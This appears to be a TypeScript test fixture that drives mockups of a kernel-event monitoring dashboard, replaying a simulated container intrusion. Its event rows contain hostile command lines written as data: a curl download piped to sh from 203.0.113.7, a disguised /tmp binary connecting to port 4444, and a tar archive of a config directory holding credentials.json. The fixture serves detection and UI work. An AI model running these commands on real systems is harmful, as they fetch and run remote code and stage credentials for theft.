import type { components } from '../api/generated/schema'

type S = components['schemas']

/** The container of the Events mockup (Events:105). */
export const CHECKOUT = '9c41d07be2a1f3c5d8e0b7a6c4f2e1d'

// Chromium on Linux sizes a closed select by its widest option, and the Process tree mockup's widest is
// "checkout-api, 9c41d07be2a1" (ProcessTree:31). "billing-worker, 4b7e19c03fa2" is 2px wider there, so the
// second container's short ID is made of narrow letters: the closed select is as wide as the mockup's everywhere.
export const CONTAINERS: S['Container'][] = [
  { id: CHECKOUT, name: 'checkout-api', image: 'registry.example/checkout-api:2.4.1' },
  { id: 'afafafafafafd6815e0c9a7b3d2f1e60', name: 'billing-worker', image: 'registry.example/billing-worker:1.9.0' },
]

/** A Tetragon exec ID: the node, the kernel time and the PID, in base64. */
export const execId = (ktime: string, pid: number): string => btoa(`lab-vm-01:${ktime}:${String(pid)}`)

// One mockup row each (Events:142-157): the time, severity, kind, command line, PID, the kernel
// time of the process's exec ID and what the entry lacks or adds. Newest first.
type Row = [string, S['Severity'], S['Kind'], string, number, string, Partial<S['Entry']>?]

const ROWS: Row[] = [
  ['14:02:11.482', 'critical', 'kprobe', '/tmp/.x/kworkerd --pool 203.0.113.7:4444', 52714, '9718625000000', {
    hook: 'tcp_connect', args: ['203.0.113.7:4444, tcp'], policy: 'tmp-binary-connect', action: 'sigkill', tags: ['network'],
  }],
  ['14:02:11.480', 'high', 'exec', '/tmp/.x/kworkerd --pool 203.0.113.7:4444', 52714, '9718625000000'],
  ['14:02:11.120', 'high', 'exec', '/bin/chmod +x /tmp/.x/kworkerd', 52712, '9718265000000'],
  ['14:02:10.990', 'medium', 'kprobe', '/usr/bin/curl -fsSL http://203.0.113.7/x.sh', 52706, '9718006000000', {
    hook: 'tcp_connect', args: ['203.0.113.7:80, tcp'], policy: 'container-exec-watch', action: 'post', tags: ['network'],
  }],
  ['14:02:10.861', 'high', 'exec', '/usr/bin/curl -fsSL http://203.0.113.7/x.sh', 52706, '9718006000000'],
  ['14:02:10.858', 'medium', 'exec', '/bin/sh', 52707, '9718003000000', { gaps: ['parent-missing'] }],
  ['14:02:10.855', 'medium', 'exec', '/bin/sh -c curl -fsSL http://203.0.113.7/x.sh | sh', 52699, '9718000000000'],
  ['14:01:58.214', 'low', 'exit', '/usr/bin/node /app/healthcheck.js', 52651, '9705000000000'],
  ['14:01:58.102', 'low', 'exec', '/usr/bin/node /app/healthcheck.js', 52651, '9705000000000'],
  ['14:01:28.210', 'low', 'exit', '/usr/bin/node /app/healthcheck.js', 52590, '9675000000000'],
  ['14:01:28.099', 'low', 'exec', '/usr/bin/node /app/healthcheck.js', 52590, '9675000000000'],
  ['14:00:58.207', 'low', 'exit', '/usr/bin/node /app/healthcheck.js', 52533, '9645000000000'],
  ['14:00:58.101', 'low', 'exec', '/usr/bin/node /app/healthcheck.js', 52533, '9645000000000'],
  ['14:00:41.770', 'medium', 'lsm', '/usr/bin/tar czf /tmp/b.tgz /app/config', 51944, '9629000000000', {
    gaps: ['truncated'], hook: 'security_file_open', args: ['/app/config/credentials.json'], policy: 'shadow-write-guard', action: 'post',
  }],
  ['14:00:37.105', 'medium', 'exec', '/bin/bash -il', 51902, '9624000000000'],
  ['13:59:12.004', 'low', 'exec', '/usr/bin/node /app/server.js', 1, '9500000000000', { gaps: ['from-procfs'] }],
]

// Who started whom: the PID of each process's parent, where the fixture knows it.
const PARENT: Record<number, number> = { 52714: 52707, 52712: 52707, 52706: 52699, 52699: 1, 51944: 1, 51902: 1 }

const at = (time: string): string => `2026-11-25T${time}Z`

/** A process of the checkout container as an entry of `pid` saw it. */
function processOf(command: string, pid: number, ktime: string): S['Process'] {
  const space = command.indexOf(' ')
  const exec = ROWS.findLast((r) => r[4] === pid && r[2] === 'exec')
  const parent = ROWS.find((r) => r[4] === PARENT[pid])
  return {
    exec_id: execId(ktime, pid),
    parent_exec_id: parent === undefined ? '' : execId(parent[5], parent[4]),
    pid,
    uid: 1000,
    // No login session, as for every container process (checkout-attack.jsonl).
    auid: 4294967295,
    binary: space < 0 ? command : command.slice(0, space),
    args: space < 0 ? '' : command.slice(space + 1),
    // The mockups draw no working directory, so the fixtures carry none (the API sends it empty when unknown).
    cwd: '',
    container_id: CHECKOUT,
    in_init_tree: true,
    started: exec === undefined ? null : at(exec[0]),
    exited: null,
    exit_signal: '',
    exit_status: null,
    replaced_by: null,
  }
}

function entryOf([time, severity, kind, command, pid, ktime, more = {}]: Row, index: number): S['Entry'] {
  return {
    id: `entry-${String(index + 1).padStart(2, '0')}`,
    at: at(time),
    node: 'lab-vm-01',
    kind,
    severity,
    process: processOf(command, pid, ktime),
    hook: '',
    args: [],
    policy: '',
    tags: [],
    action: '',
    gaps: [],
    exit_signal: '',
    // The health checks end well.
    exit_status: kind === 'exit' ? 0 : null,
    ...more,
  }
}

/** The 16 entries of the Events mockup, newest first. */
export const LEDGER_EVENTS: S['Entry'][] = ROWS.map(entryOf)

/** The selected entry of the mockup: the connection the kernel killed. */
export const FIRST_ENTRY = 'entry-01'

const byPid = (pid: number): S['Process'] => {
  const found = LEDGER_EVENTS.find((e) => e.process.pid === pid)
  if (found === undefined) throw new Error(`no fixture process ${String(pid)}`)
  return found.process
}

/** What `entry(FIRST_ENTRY)` answers (Events:100-110): the process, its container and its ancestors. */
export const FIRST_DETAIL: S['EntryDetail'] = {
  entry: LEDGER_EVENTS[0]!,
  process: LEDGER_EVENTS[0]!.process,
  container: CONTAINERS[0]!,
  lineage: [byPid(52707), byPid(52699), byPid(1)],
}
